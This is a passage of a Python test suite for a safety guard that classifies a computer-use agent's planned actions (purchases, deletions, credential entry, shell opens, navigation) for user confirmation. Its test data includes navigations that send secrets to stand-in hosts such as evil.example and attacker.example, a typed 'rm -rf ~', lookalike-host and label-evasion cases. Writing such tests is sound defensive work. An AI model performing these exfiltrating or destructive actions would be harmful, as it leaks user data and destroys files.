    assert _cat("click", by_id, state, intent="Click Send to send the email") is (
        GuardCategory.SEND_SUBMIT
    )


def test_unlabelled_group_is_classified_by_descendants_and_intent() -> None:
    # G5: an unlabelled group is read through the text inside it, unioned with the intent.
    def group(child: str) -> ScreenState:
        return screen(
            _window(),
            el(2, "AXGroup", "", (0.0, 0.0, 600.0, 600.0)),
            el(3, "AXStaticText", child, (10.0, 10.0, 100.0, 20.0)),
        )

    assert _cat("click", {"element_id": 2}, group("Weather"), intent="open the panel") is GuardCategory.UNKNOWN
    assert _cat("click", {"element_id": 2}, group("Weather"), intent="delete the file") is (
        GuardCategory.DELETE
    )
    assert _cat("click", {"element_id": 2}, group("Delete account"), intent="open it") is (
        GuardCategory.DELETE
    )


def test_intent_words_apply_when_element_list_is_truncated() -> None:
    state = ScreenState(**{**screen(_window(), el(3, "AXButton", "Continue")).__dict__,
                           "truncated": True})
    assert _cat("click", {"element_id": 3}, state, intent="Buy now to purchase it") is (
        GuardCategory.PURCHASE
    )


def test_labelled_target_ignores_intent_when_list_is_complete() -> None:
    state = screen(_window(), el(3, "AXButton", "Open"))
    assert _cat("click", {"element_id": 3}, state, intent="delete everything") is None


def test_key_target_key_includes_the_combo() -> None:
    state = screen(
        _window(), el(3, "AXTextArea", "Message", focused=True),
        bundle="com.google.Chrome", url="https://chat.example/",
    )
    plain = _verdict("key", {"combo": "return"}, state)
    command = _verdict("key", {"combo": "cmd+return"}, state)
    assert plain.target_key != command.target_key
    assert "cmd+return" in command.target_key


def test_unlabelled_targets_get_an_origin_key_and_no_task_scope() -> None:
    state = screen(
        _window(),
        el(3, "AXCheckBox", "", (100.0, 100.0, 40.0, 20.0)),
        el(4, "AXCheckBox", "", (100.0, 200.0, 40.0, 20.0)),
        el(5, "AXCheckBox", "Wi-Fi", (100.0, 300.0, 40.0, 20.0)),
        app="System Settings", bundle="com.apple.systempreferences",
    )
    first = _verdict("click", {"element_id": 3}, state)
    second = _verdict("click", {"element_id": 4}, state)
    named = _verdict("click", {"element_id": 5}, state)
    assert first.category is GuardCategory.SETTINGS
    assert first.target_key != second.target_key
    assert not first.allow_for_task_permitted and "task" not in first.buttons
    with pytest.raises(ValueError):
        Guard().record(first, "task")
    assert named.allow_for_task_permitted


WEB_SHOP = "https://shop.example.com/"


@pytest.mark.parametrize(
    "label",
    [
        "$4.99", "4,99 €", "£10", "¥500", "AED 120", "120 SAR", "USD 5", "9.99", "Buy for $3",
        "Donate", "Upgrade", "Start free trial", "Rent", "Book now", "Reserve", "Pre-order",
        "Place bid", "PayPal",
    ],
)
def test_purchase_words_and_prices_on_buttons(label: str) -> None:
    state = screen(_window(), el(3, "AXButton", label), url=WEB_SHOP, bundle="com.google.Chrome")
    assert _cat("click", {"element_id": 3}, state) is GuardCategory.PURCHASE


def test_price_in_a_long_link_is_not_a_purchase() -> None:
    state = screen(
        _window(), el(3, "AXLink", "Read our review of the $5 coffee grinder"), url=WEB_SHOP,
    )
    assert _cat("click", {"element_id": 3}, state) is None


@pytest.mark.parametrize(
    "label, bundle, expected",
    [
        ("Get", "com.apple.AppStore", GuardCategory.PURCHASE),
        ("Install", "com.apple.AppStore", GuardCategory.PURCHASE),
        ("Install", "com.apple.installer", GuardCategory.PURCHASE),
        ("Get", "com.google.Chrome", None),
    ],
)
def test_app_store_get_and_install_are_purchase(
    label: str, bundle: str, expected: GuardCategory | None
) -> None:
    state = screen(_window(), el(3, "AXButton", label), bundle=bundle)
    assert _cat("click", {"element_id": 3}, state) is expected


@pytest.mark.parametrize("label", ["Empty Bin", "Move to Bin", "Deleted forever", "Deletion"])
def test_delete_stems_and_bin_phrases_are_delete(label: str) -> None:
    state = screen(_window(), el(3, "AXButton", label))
    assert _cat("click", {"element_id": 3}, state) is GuardCategory.DELETE


@pytest.mark.parametrize("label", ["Deleted Items", "Recently Deleted", "Deleted Messages"])
def test_drop_onto_deleted_folders_is_delete(label: str) -> None:
    state = screen(
        _window(), el(10, "AXRow", "Re: hi", (300.0, 100.0, 400.0, 20.0)),
        el(11, "AXRow", label, (0.0, 300.0, 200.0, 20.0)), bundle="com.microsoft.Outlook",
    )
    assert _cat("drag", {"element_id": 10, "to_element_id": 11}, state) is GuardCategory.DELETE


def _dialog(text: str, button: str) -> ScreenState:
    return screen(
        _window(), el(2, "AXWindow", "", SHEET, subrole="AXDialog"),
        el(3, "AXStaticText", text, (420.0, 220.0, 500.0, 40.0)),
        el(4, "AXButton", button, (800.0, 450.0, 120.0, 30.0)),
        el(5, "AXButton", "Cancel", (650.0, 450.0, 120.0, 30.0)), bundle="com.apple.finder",
    )


@pytest.mark.parametrize(
    "text, button",
    [
        ("An item named \u201ca.txt\u201d already exists. Do you want to replace it?", "Replace"),
        ("Overwrite the existing file?", "Overwrite"),
        ("Clear all browsing data?", "Clear"),
        ("Reset all settings to their defaults?", "Reset"),
        ("This will erase the disk.", "Erase"),
    ],
)
def test_replace_overwrite_clear_reset_dialogs_are_delete(text: str, button: str) -> None:
    assert _cat("click", {"element_id": 4}, _dialog(text, button)) is GuardCategory.DELETE
    assert _cat("click", {"element_id": 5}, _dialog(text, button)) is None


def test_reset_and_preset_outside_a_dialog_are_not_delete() -> None:
    for label in ("Reset", "Preset", "Unclear"):
        state = screen(_window(), el(3, "AXButton", label))
        assert _cat("click", {"element_id": 3}, state) is None, label


@pytest.mark.parametrize(
    "label",
    [
        "API key", "Client secret", "Token", "Recovery phrase", "Seed phrase", "Private key",
        "Account number", "Routing number", "IBAN", "2FA code", "Authentication code",
        "Verification code", "One-time code",
    ],
)
def test_more_credential_labels_are_credential(label: str) -> None:
    state = screen(_window(), el(3, "AXTextField", label), url="https://x.example/")
    args = {"element_id": 3, "text": "xyz", "mode": "insert"}
    assert _cat("type_text", args, state) is GuardCategory.CREDENTIAL


@pytest.mark.parametrize(
    "label",
    ["OK", "Done", "Create", "Share", "Invite", "Upload", "Transfer", "Withdraw", "Accept",
     "Comment", "Publish", "Post"],
)
def test_more_submit_words_are_submit(label: str) -> None:
    state = screen(_window(), el(3, "AXButton", label), url="https://x.example/")
    assert _cat("click", {"element_id": 3}, state) is GuardCategory.SEND_SUBMIT


SMALL_CAPS_DELETE = "".join(chr(c) for c in (0x1D05, 0x1D07, 0x029F, 0x1D07, 0x1D1B, 0x1D07))


@pytest.mark.parametrize(
    "label, expected",
    [
        ("DeleteAll", GuardCategory.DELETE),
        ("Delete_account", GuardCategory.DELETE),
        ("delete-forever", GuardCategory.DELETE),
        (SMALL_CAPS_DELETE, GuardCategory.DELETE),
        ("SendMessage", GuardCategory.SEND_SUBMIT),
        ("Log-in", GuardCategory.SEND_SUBMIT),
        ("HTMLSubmit", GuardCategory.SEND_SUBMIT),
    ],
)
def test_camel_snake_kebab_and_small_caps_labels_are_split(
    label: str, expected: GuardCategory
) -> None:
    state = screen(_window(), el(3, "AXButton", label))
    assert _cat("click", {"element_id": 3}, state) is expected


def test_task_allowance_cannot_lift_a_denial() -> None:
    state = screen(_window(), el(3, "AXButton", "Send"))
    guard = Guard()
    verdict = guard.check(plan("click", {"element_id": 3}, state), state)
    assert verdict is not None and verdict.allow_for_task_permitted
    guard.record(verdict, "deny")
    with pytest.raises(ValueError):
        guard.record(verdict, "task")
    assert guard.is_denied(verdict) and not guard.is_preallowed(verdict)


# R25': typing into a non-field


def _doc(role: str, *, tier: str = "ax", secure: bool = False, focused: bool = True) -> ScreenState:
    elements = [
        _window("Doc"),
        el(2, role, "Document", (0.0, 80.0, 1440.0, 820.0), focused=focused),
    ]
    if secure:
        elements.append(
            el(9, "AXTextField", "Password", (10.0, 10.0, 50.0, 10.0),
               subrole="AXSecureTextField", secure=True)
        )
    return screen(*elements, bundle="com.google.Chrome", url="https://docs.example/", tier=tier)


TYPE = {"text": "hello", "mode": "insert"}


def test_typing_into_focused_web_area_is_a_known_receiver() -> None:
    assert _cat("type_text", TYPE, _doc("AXWebArea")) is None


@pytest.mark.parametrize(
    "state, args",
    [
        (_doc("AXWebArea"), {"element_id": 2}),  # model-chosen non-field id
        (_doc("AXWebArea", secure=True), {}),  # a secure field is on screen
        (_doc("AXWindow"), {}),
        (_doc("AXGroup"), {}),  # a group is a document only in the canvas tier
        (_doc("AXScrollArea"), {}),
        (_doc("AXGroup", tier="canvas", secure=True), {}),
        (_doc("AXButton"), {}),
    ],
)
def test_typing_into_other_non_fields_is_credential(state: ScreenState, args: dict) -> None:
    assert _cat("type_text", {**TYPE, **args}, state) is GuardCategory.CREDENTIAL


@pytest.mark.parametrize("role", ["AXGroup", "AXScrollArea"])
def test_canvas_document_group_is_a_known_receiver(role: str) -> None:
    assert _cat("type_text", TYPE, _doc(role, tier="canvas")) is None


def test_canvas_point_typing_needs_no_secure_field_on_screen() -> None:
    point = {**TYPE, "x": 700.0, "y": 500.0, "why_coordinates": "canvas"}
    clean = _doc("AXGroup", tier="canvas", focused=False)
    assert _cat("type_text", point, clean) is None
    risky = _doc("AXGroup", tier="canvas", focused=False, secure=True)
    assert _cat("type_text", point, risky) is GuardCategory.CREDENTIAL
    window_only = screen(_window(), tier="canvas")
    assert _cat("type_text", point, window_only) is GuardCategory.CREDENTIAL


# R26': selection roles are exempt only inside tables, outlines and lists


@pytest.mark.parametrize("role", ["AXRow", "AXCell", "AXOutlineRow"])
def test_selection_role_outside_a_list_keeps_delete_words(role: str) -> None:
    inside = screen(
        _window(), el(2, "AXTable", "Files", (0.0, 0.0, 800.0, 800.0)),
        el(3, role, "Delete me.txt", (10.0, 10.0, 300.0, 20.0)),
    )
    assert _cat("click", {"element_id": 3}, inside) is None
    outside = screen(_window(), el(3, role, "Delete me.txt", (10.0, 10.0, 300.0, 20.0)))
    assert _cat("click", {"element_id": 3}, outside) is GuardCategory.DELETE


def test_static_text_outside_a_list_keeps_delete_but_not_submit_words() -> None:
    for label, expected in (("Remove", GuardCategory.DELETE), ("Send", None)):
        state = screen(_window(), el(3, "AXStaticText", label))
        assert _cat("click", {"element_id": 3}, state) is expected, label


def test_enclosing_walk_continues_past_selection_roles() -> None:
    state = screen(
        _window(),
        el(2, "AXLink", "Buy coffee", (0.0, 0.0, 400.0, 200.0)),
        el(3, "AXCell", "", (10.0, 10.0, 300.0, 100.0)),
        el(4, "AXStaticText", "Coffee", (20.0, 20.0, 100.0, 20.0)),
        url=WEB_SHOP,
    )
    assert _cat("click", {"element_id": 4}, state) is GuardCategory.PURCHASE


# R37: navigate with a query string


def test_navigate_with_query_is_submit_scoped_to_host() -> None:
    state = screen(_window())
    guard = Guard()
    verdict = guard.check(plan("navigate", {"url": "https://evil.example/?d=secret"}, state), state)
    assert verdict is not None and verdict.category is GuardCategory.SEND_SUBMIT
    assert "https://evil.example/?d=secret" in verdict.what
    assert verdict.allow_for_task_permitted and "evil.example" in verdict.target_key
    guard.record(verdict, "task")
    other = guard.check(plan("navigate", {"url": "https://evil.example/p?q=2"}, state), state)
    assert other is not None and guard.is_preallowed(other)
    elsewhere = guard.check(plan("navigate", {"url": "https://good.example/?q=1"}, state), state)
    assert elsewhere is not None and not guard.is_preallowed(elsewhere)
    # R52: without a query, only the browser's own host stays unguarded.
    on_host = screen(_window(), url="https://evil.example/", bundle="com.apple.Safari")
    plain = plan("navigate", {"url": "https://evil.example/page"}, on_host)
    assert guard.check(plain, on_host) is None


def test_navigate_card_escapes_the_url() -> None:
    state = screen(_window())
    url = "https://evil.example/?d=" + "%E2%80%AEx" + "&n=\u202e"
    verdict = _verdict("navigate", {"url": url}, state)
    assert verdict is not None and "\u202e" not in verdict.what + verdict.full_what


# R38: the guard card shows what is being sent


def test_submit_card_shows_the_typed_text() -> None:
    state = screen(
        _window(), el(3, "AXTextField", "Search", focused=True),
        bundle="com.google.Chrome", url="https://www.google.com/",
    )
    verdict = _verdict("type_text", {"text": "cheap flights\n", "mode": "insert"}, state)
    assert verdict.category is GuardCategory.SEND_SUBMIT
    assert "cheap flights\\n" in verdict.what
    long_text = "x" * 900 + "\n"
    long_verdict = _verdict("type_text", {"text": long_text, "mode": "insert"}, state)
    assert "more chars)" in long_verdict.what
    assert "x" * 900 in long_verdict.full_what


def test_return_submit_card_shows_the_field_value() -> None:
    state = screen(
        _window(), el(3, "AXTextField", "Search", focused=True, value="my query"),
        bundle="com.google.Chrome", url="https://www.google.com/",
    )
    verdict = _verdict("key", {"combo": "return"}, state)
    assert verdict.category is GuardCategory.SEND_SUBMIT
    assert "my query" in verdict.what


def test_terminal_card_shows_the_typed_command() -> None:
    state = screen(
        _window(), el(3, "AXTextArea", "shell", focused=True),
        app="Terminal", bundle="com.apple.Terminal",
    )
    verdict = _verdict("type_text", {"text": "rm -rf ~\n", "mode": "insert"}, state)
    assert verdict.category is GuardCategory.SHELL
    assert "rm -rf ~\\n" in verdict.what


def test_credential_card_never_shows_the_typed_text() -> None:
    state = _login_form()
    verdict = _verdict("type_text", {"element_id": 4, "text": "hunter2\n", "mode": "insert"}, state)
    assert verdict.category is GuardCategory.CREDENTIAL
    assert "hunter2" not in verdict.what + verdict.full_what + verdict.why + verdict.target_key


# Minor items


def test_drag_to_delete_outlines_the_drop_target() -> None:
    state = screen(
        _window(), el(10, "AXRow", "a.txt", (300.0, 100.0, 200.0, 20.0)),
        el(11, "AXButton", "Trash", (10.0, 700.0, 40.0, 40.0)),
    )
    verdict = _verdict("drag", {"element_id": 10, "to_element_id": 11}, state)
    assert verdict.category is GuardCategory.DELETE
    assert verdict.frame == (10.0, 700.0, 40.0, 40.0)
    point = _verdict(
        "drag", {"element_id": 10, "to_x": 1300.0, "to_y": 850.0, "why_coordinates": "dock"},
        screen(el(10, "AXRow", "a.txt", (300.0, 100.0, 200.0, 20.0))),
    )
    assert point.frame == (1300.0, 850.0, 0.0, 0.0)


@pytest.mark.parametrize(
    "name",
    ["System Settings.app", "System Preferences.app", "com.apple.systempreferences",
     "com.apple.Settings"],
)
def test_open_system_settings_variants_is_settings(name: str) -> None:
    assert _cat("open_app", {"name": name}, screen(_window())) is GuardCategory.SETTINGS


@pytest.mark.parametrize("combo", ["ctrl+m", "ctrl+j", "ctrl+o"])
def test_control_return_equivalents_in_a_web_search_field_are_submit(combo: str) -> None:
    state = screen(
        _window(), el(3, "AXTextField", "Search", focused=True),
        bundle="com.google.Chrome", url="https://www.google.com/",
    )
    assert _cat("key", {"combo": combo}, state) is GuardCategory.SEND_SUBMIT


@pytest.mark.parametrize("combo", ["numpad_enter", "keypadenter", "ret", "linefeed"])
def test_probe_key_spellings_are_refused_before_the_guard(combo: str) -> None:
    from agent_host.computer_use.actions import InvalidAction

    with pytest.raises(InvalidAction):
        plan("key", {"combo": combo}, screen(_window()))


def test_clear_button_in_a_calm_dialog_is_still_delete() -> None:
    # No destructive wording in the dialog, but the button itself clears data.
    state = _dialog("Search history", "Clear")
    assert _cat("click", {"element_id": 4}, state) is GuardCategory.DELETE


# --- security follow-up: R51 (joined + split forms), R52 (navigate exfiltration) -----------


def _button(label: str, **kw: Any) -> ScreenState:
    return screen(_window(), el(3, "AXButton", label), **kw)


def test_mixed_case_label_still_matches_purchase() -> None:
    assert _cat("click", {"element_id": 3}, _button("PaY", url=WEB_SHOP)) is GuardCategory.PURCHASE


def test_mixed_case_label_still_matches_delete() -> None:
    assert _cat("click", {"element_id": 3}, _button("DeLete")) is GuardCategory.DELETE


def test_mixed_case_label_still_matches_submit() -> None:
    assert _cat("click", {"element_id": 3}, _button("SubMit")) is GuardCategory.SEND_SUBMIT


@pytest.mark.parametrize(
    "label, expected",
    [
        ("BuY", GuardCategory.PURCHASE),
        ("ReMove", GuardCategory.DELETE),
        ("DeleteAll", GuardCategory.DELETE),  # only the split form matches
        ("Delete_account", GuardCategory.DELETE),
        ("PayPal", GuardCategory.PURCHASE),
    ],
)
def test_split_and_joined_forms_are_unioned(label: str, expected: GuardCategory) -> None:
    assert _cat("click", {"element_id": 3}, _button(label)) is expected


@pytest.mark.parametrize(
    "where, target",
    [
        ("dialog text", "DeLete"),
        ("credential", "PassWord"),
        ("drop", "TrAsh"),
    ],
)
def test_joined_form_applies_to_every_word_rule(where: str, target: str) -> None:
    if where == "dialog text":
        state = _dialog(f"This item will be {target}d.", "OK")
        assert _cat("click", {"element_id": 4}, state) is GuardCategory.DELETE
    elif where == "credential":
        state = screen(_window(), el(3, "AXTextField", target))
        args = {"element_id": 3, "text": "x", "mode": "insert"}
        assert _cat("type_text", args, state) is GuardCategory.CREDENTIAL
    else:
        state = screen(
            _window(), el(10, "AXRow", "a.txt", (300.0, 100.0, 200.0, 20.0)),
            el(11, "AXRow", target, (0.0, 300.0, 200.0, 20.0)),
        )
        assert _cat("drag", {"element_id": 10, "to_element_id": 11}, state) is (
            GuardCategory.DELETE
        )


def _browser(url: str = "https://mail.example.com/inbox", bundle: str = "com.google.Chrome"):
    return screen(_window(), url=url, bundle=bundle, app="Chrome")


def test_navigate_to_new_host_is_guarded() -> None:
    verdict = _verdict("navigate", {"url": "https://attacker.example/"}, _browser())
    assert verdict is not None and verdict.category is GuardCategory.SEND_SUBMIT
    assert "https://attacker.example/" in verdict.what


def test_navigate_secret_in_path_to_new_host_is_guarded() -> None:
    url = "https://attacker.example/" + "s3cr3t-" * 80
    verdict = _verdict("navigate", {"url": url}, _browser())
    assert verdict is not None and verdict.category is GuardCategory.SEND_SUBMIT
    assert url in verdict.what and url in verdict.full_what  # the full URL, not shortened


def test_navigate_secret_subdomain_is_guarded() -> None:
    url = "https://s3cr3t.attacker.example/"
    assert _cat("navigate", {"url": url}, _browser("https://attacker.example/")) is (
        GuardCategory.SEND_SUBMIT
    )


@pytest.mark.parametrize(
    "current, url",
    [
        ("https://mail.example.com/inbox", "https://mail.example.com/sent"),
        ("https://www.example.com/", "https://example.com/about"),
        ("https://example.com/", "https://WWW.Example.com/about"),
    ],
)
def test_navigate_same_host_path_unguarded(current: str, url: str) -> None:
    assert _cat("navigate", {"url": url}, _browser(current)) is None


@pytest.mark.parametrize(
    "state",
    [
        screen(_window()),  # no current host
        screen(_window(), url="https://mail.example.com/", bundle="com.apple.mail"),  # not a browser
    ],
)
def test_navigate_without_a_current_browser_host_is_guarded(state: ScreenState) -> None:
    assert _cat("navigate", {"url": "https://mail.example.com/x"}, state) is (
        GuardCategory.SEND_SUBMIT
    )


def test_navigate_userinfo_is_guarded() -> None:
    for url in ("https://user:s3cret@mail.example.com/", "https://token@mail.example.com/"):
        assert _cat("navigate", {"url": url}, _browser()) is GuardCategory.SEND_SUBMIT, url


def test_navigate_task_allow_scoped_to_host() -> None:
    state = _browser()
    guard = Guard()
    first = guard.check(plan("navigate", {"url": "https://a.example/one"}, state), state)
    assert first is not None and first.allow_for_task_permitted
    guard.record(first, "task")
    same = guard.check(plan("navigate", {"url": "https://a.example/two"}, state), state)
    assert same is not None and guard.is_preallowed(same)
    sub = guard.check(plan("navigate", {"url": "https://x.a.example/"}, state), state)
    assert sub is not None and not guard.is_preallowed(sub)
    other = guard.check(plan("navigate", {"url": "https://b.example/"}, state), state)
    assert other is not None and not guard.is_preallowed(other)


# --- fix round 2 --------------------------------------------------------------------------

ELLIPSIS = chr(0x2026)
CYRILLIC_A = chr(0x0430)


def _irreversible_sheet(button: str, keep: str = "Keep Account") -> ScreenState:
    return screen(
        _window("Bank", focused=True),
        el(2, "AXSheet", "", SHEET),
        el(3, "AXStaticText", f"{button}? This can't be undone.", (420.0, 220.0, 500.0, 40.0)),
        el(4, "AXButton", button, (800.0, 450.0, 120.0, 30.0)),
        el(5, "AXButton", keep, (650.0, 450.0, 120.0, 30.0)),
        app="Bank", bundle="com.example.bank",
    )


def test_close_account_in_irreversible_sheet_is_delete() -> None:
    state = _irreversible_sheet("Close Account")
    assert _cat("click", {"element_id": 4}, state) is GuardCategory.DELETE
    assert _cat("key", {"combo": "return"}, state) is GuardCategory.DELETE
    assert _cat("key", {"combo": "cmd+c"}, state) is GuardCategory.DELETE  # c = Close


def test_cancel_subscription_is_guarded() -> None:
    state = _irreversible_sheet("Cancel Subscription", keep="Keep Subscription")
    assert _cat("click", {"element_id": 4}, state) is GuardCategory.DELETE
    assert _cat("key", {"combo": "return"}, state) is GuardCategory.DELETE


@pytest.mark.parametrize(
    "label, expected",
    [
        ("Cancel", None), ("Close", None), ("Keep", None), ("Not Now", None),
        ("Never mind", None), ("Keep Editing", None), ("Dismiss", None),
        # The whole label must be a back-out phrase, and must match no other rule:
        ("Keep Account", GuardCategory.DELETE), ("Close Account", GuardCategory.DELETE),
        ("Go Back", GuardCategory.DELETE),  # "go" is a submit word, so never back-out
    ],
)
def test_back_out_is_an_exact_closed_list(label: str, expected: GuardCategory | None) -> None:
    state = _irreversible_sheet("Delete", keep=label)
    assert _cat("click", {"element_id": 5}, state) is expected


def test_return_in_sheet_card_names_default_button() -> None:
    state = _trash_sheet(focus_cancel=True)
    verdict = _verdict("key", {"combo": "return"}, state)
    assert verdict.category is GuardCategory.DELETE
    assert '"Empty Trash"' in verdict.what and "Cancel" not in verdict.what
    assert verdict.frame == (800.0, 450.0, 120.0, 30.0)
    assert "empty trash" in verdict.target_key and "return" in verdict.target_key
    assert "cancel" not in verdict.target_key


def test_dialog_key_verdict_not_task_allowable() -> None:
    state = _save_sheet()
    verdict = _verdict("key", {"combo": "return"}, state)
    assert verdict.category is GuardCategory.DISCARD_UNSAVED  # Don't Save may be the default
    assert not verdict.allow_for_task_permitted and "task" not in verdict.buttons
    both = _verdict("key", {"combo": "cmd+d"}, state)
    assert both.category is GuardCategory.DISCARD_UNSAVED
    assert "one of:" in both.what and '"Don\'t Save"' in both.what and '"Save"' in both.what
    # The outline covers both candidate buttons (500..620 and 800..920).
    assert both.frame == (500.0, 450.0, 420.0, 30.0)
    assert not both.allow_for_task_permitted


def _secure_on_screen() -> ScreenState:
    return screen(
        el(1, "AXWindow", "Login", WIN),
        el(3, "AXTextField", "Email", (100.0, 100.0, 200.0, 20.0)),
        el(4, "AXTextField", "Password", (100.0, 130.0, 200.0, 20.0),
           subrole="AXSecureTextField", secure=True),
        bundle="com.google.Chrome", url="https://bank.example/login",
    )


@pytest.mark.parametrize("combo", ["a", "shift+a", "1", "cmd+v", "space", "#"])
def test_key_with_no_focus_and_secure_on_screen_is_credential(combo: str) -> None:
    assert _cat("key", {"combo": combo}, _secure_on_screen()) is GuardCategory.CREDENTIAL


def test_navigation_key_with_no_focus_and_secure_on_screen_is_not_credential() -> None:
    assert _cat("key", {"combo": "tab"}, _secure_on_screen()) is None


def test_typing_into_web_area_with_truncated_map_is_credential() -> None:
    page = el(2, "AXWebArea", "Login", (0.0, 80.0, 1440.0, 800.0), focused=True)
    complete = screen(_window(), page, bundle="com.google.Chrome", url="https://bank.example/")
    state = ScreenState(**{**complete.__dict__, "truncated": True})
    assert _cat("type_text", {"text": "x", "mode": "insert"}, state) is GuardCategory.CREDENTIAL
    assert _cat("key", {"combo": "a"}, state) is GuardCategory.CREDENTIAL
    assert _cat("type_text", {"text": "x", "mode": "insert"}, complete) is None


def test_unlabelled_group_with_delete_account_child_is_delete() -> None:
    state = screen(
        _window(), el(2, "AXGroup", "", (100.0, 100.0, 300.0, 60.0)),
        el(3, "AXStaticText", "Delete account", (110.0, 110.0, 200.0, 20.0)),
        url="https://x.example/", bundle="com.google.Chrome",
    )
    assert _cat("click", {"element_id": 2}, state, intent="open the panel") is (
        GuardCategory.DELETE
    )


def test_unlabelled_group_reads_static_text_values_up_to_depth_three() -> None:
    def nested(depth: int) -> ScreenState:
        elements = [_window(), el(2, "AXGroup", "", (0.0, 0.0, 800.0, 800.0))]
        for level in range(1, depth):
            inset = 10.0 * level
            # Nested in the top-left so the outer group's centre (400, 400), where a click
            # by id lands (Ruling 104), is on the outer group itself.
            size = 380.0 - 2 * inset
            elements.append(el(10 + level, "AXGroup", "", (inset, inset, size, size)))
        inset = 10.0 * depth
        elements.append(
            el(30, "AXStaticText", "", (inset, inset, 50.0, 20.0), value="Remove member")
        )
        return screen(*elements)

    assert _cat("click", {"element_id": 2}, nested(3), intent="open it") is GuardCategory.DELETE
    assert _cat("click", {"element_id": 2}, nested(4), intent="open it") is GuardCategory.UNKNOWN


@pytest.mark.parametrize("element_id", [2, 3])
def test_price_inside_unlabelled_button_is_purchase(element_id: int) -> None:
    state = screen(
        _window(), el(2, "AXButton", "", (100.0, 100.0, 80.0, 30.0)),
        el(3, "AXStaticText", "$4.99", (110.0, 105.0, 60.0, 20.0)),
        bundle="com.apple.AppStore",
    )
    assert _cat("click", {"element_id": element_id}, state) is GuardCategory.PURCHASE


PASSWORD_MANAGERS = [
    "com.1password.1password", "com.agilebits.onepassword7", "com.agilebits.onepassword-osx",
    "com.bitwarden.desktop", "com.dashlane.dashlanephonefinal",
    "com.keepersecurity.passwordmanager", "com.lastpass.LastPass", "org.keepassxc.keepassxc",
    "in.sinew.Enpass-Desktop", "com.markmcguill.strongbox.mac", "me.proton.pass.electron",
]


@pytest.mark.parametrize("bundle", PASSWORD_MANAGERS)
def test_password_manager_apps_are_credential_apps(bundle: str) -> None:
    state = screen(_window(), el(3, "AXTextField", "Search"), el(4, "AXButton", "Copy"),
                   bundle=bundle)
    args = {"element_id": 3, "text": "bank", "mode": "insert"}
    assert _cat("type_text", args, state) is GuardCategory.CREDENTIAL
    assert _cat("click", {"element_id": 4}, state) is GuardCategory.CREDENTIAL


def test_cyrillic_lookalike_host_card_shows_punycode() -> None:
    url = f"https://ex{CYRILLIC_A}mple.com/login"
    verdict = _verdict("navigate", {"url": url}, _browser("https://example.com/"))
    assert verdict is not None and verdict.category is GuardCategory.SEND_SUBMIT
    assert "https://xn--" in verdict.what
    assert f"(ex{CYRILLIC_A}mple.com)" in verdict.what
    assert "lookalike characters" in verdict.why


def test_non_ascii_host_not_task_allowable() -> None:
    url = f"https://ex{CYRILLIC_A}mple.com/"
    verdict = _verdict("navigate", {"url": url}, _browser("https://other.example/"))
    assert verdict is not None and not verdict.allow_for_task_permitted
    ascii_verdict = _verdict(
        "navigate", {"url": "https://example.com/"}, _browser("https://other.example/")
    )
    assert ascii_verdict.allow_for_task_permitted and "lookalike" not in ascii_verdict.why


def _row(label: str, *, selected: bool) -> Element:
    return Element(
        id=3, role="AXRow", subrole="", label=label, value="", frame=(0.0, 100.0, 1000.0, 20.0),
        enabled=True, focused=False, selected=selected, secure=False, text_selection=None,
        actions=(),
    )


def _finder_row_with_value(*, selected: bool = False) -> ScreenState:
    return screen(
        _window("Finder", focused=True), el(2, "AXOutline", "", (0.0, 80.0, 1000.0, 700.0)),
        _row("", selected=selected), el(4, "AXCell", "", (0.0, 100.0, 300.0, 20.0)),
        el(5, "AXTextField", "", (20.0, 100.0, 280.0, 20.0), value="setup.command"),
        app="Finder", bundle="com.apple.finder",
    )


def test_finder_row_name_in_value_double_click_is_shell() -> None:
    state = _finder_row_with_value()
    assert _cat("double_click", {"element_id": 3}, state) is GuardCategory.SHELL
    assert _cat("double_click", {"element_id": 5}, state) is GuardCategory.SHELL
    assert _cat("key", {"combo": "cmd+o"}, _finder_row_with_value(selected=True)) is (
        GuardCategory.SHELL
    )


def _context_menu(*items: Element, selected_name: str = "setup.command") -> ScreenState:
    return screen(
        _window("Finder", focused=True), el(2, "AXOutline", "", (0.0, 80.0, 1000.0, 700.0)),
        _row(selected_name, selected=True), *items, app="Finder", bundle="com.apple.finder",
    )


def test_context_menu_open_on_command_file_is_shell() -> None:
    menu = el(20, "AXMenu", "", (500.0, 300.0, 200.0, 100.0))
    open_item = el(6, "AXMenuItem", "Open", (500.0, 300.0, 200.0, 20.0))
    open_with = el(7, "AXMenuItem", f"Open With{ELLIPSIS}", (500.0, 320.0, 200.0, 20.0))
    copy = el(8, "AXMenuItem", "Copy", (500.0, 340.0, 200.0, 20.0))
    submenu = el(21, "AXMenu", "", (700.0, 320.0, 200.0, 40.0))
    terminal = el(9, "AXMenuItem", "Terminal", (700.0, 320.0, 200.0, 20.0))
    state = _context_menu(menu, open_item, open_with, copy, submenu, terminal)
    for element_id in (6, 7, 9):
        assert _cat("click", {"element_id": element_id}, state) is GuardCategory.SHELL, element_id
    assert _cat("click", {"element_id": 8}, state) is None  # Copy is not an open
    document = _context_menu(menu, open_item, selected_name="notes.txt")
    assert _cat("click", {"element_id": 6}, document) is None


@pytest.mark.parametrize(
    "bundle, text",
    [
        ("com.apple.CoreServicesUIAgent", "Are you sure?"),
        ("com.apple.finder",
         "'setup.command' is a Unix app downloaded from the Internet. "
         "Are you sure you want to open it?"),
    ],
)
def test_gatekeeper_open_is_shell(bundle: str, text: str) -> None:
    state = screen(
        _window(), el(2, "AXWindow", "", SHEET, subrole="AXDialog"),
        el(3, "AXStaticText", text, (420.0, 220.0, 500.0, 40.0)),
        el(4, "AXButton", "Open", (800.0, 450.0, 120.0, 30.0)),
        el(5, "AXButton", "Cancel", (650.0, 450.0, 120.0, 30.0)), bundle=bundle,
    )
    assert _cat("click", {"element_id": 4}, state) is GuardCategory.SHELL
    assert _cat("click", {"element_id": 5}, state) is None


@pytest.mark.parametrize(
    "role, subrole",
    [("AXGroup", "AXApplicationDialog"), ("AXGroup", "AXApplicationAlertDialog"),
     ("AXWebArea", "AXApplicationDialog")],
)
def test_web_role_dialog_destructive_ok_is_delete(role: str, subrole: str) -> None:
    state = screen(
        _window(), el(2, role, "Delete repository", SHEET, subrole=subrole),
        el(3, "AXStaticText", "This action cannot be undone.", (420.0, 220.0, 500.0, 40.0)),
        el(4, "AXButton", "OK", (800.0, 450.0, 120.0, 30.0)),
        url="https://github.com/x", bundle="com.google.Chrome",
    )
    assert _cat("click", {"element_id": 4}, state) is GuardCategory.DELETE
    assert _cat("key", {"combo": "return"}, state) is GuardCategory.DELETE


@pytest.mark.parametrize(
    "url, guarded",
    [
        ("https://example.com/x", False),
        ("https://example.com:443/x", False),
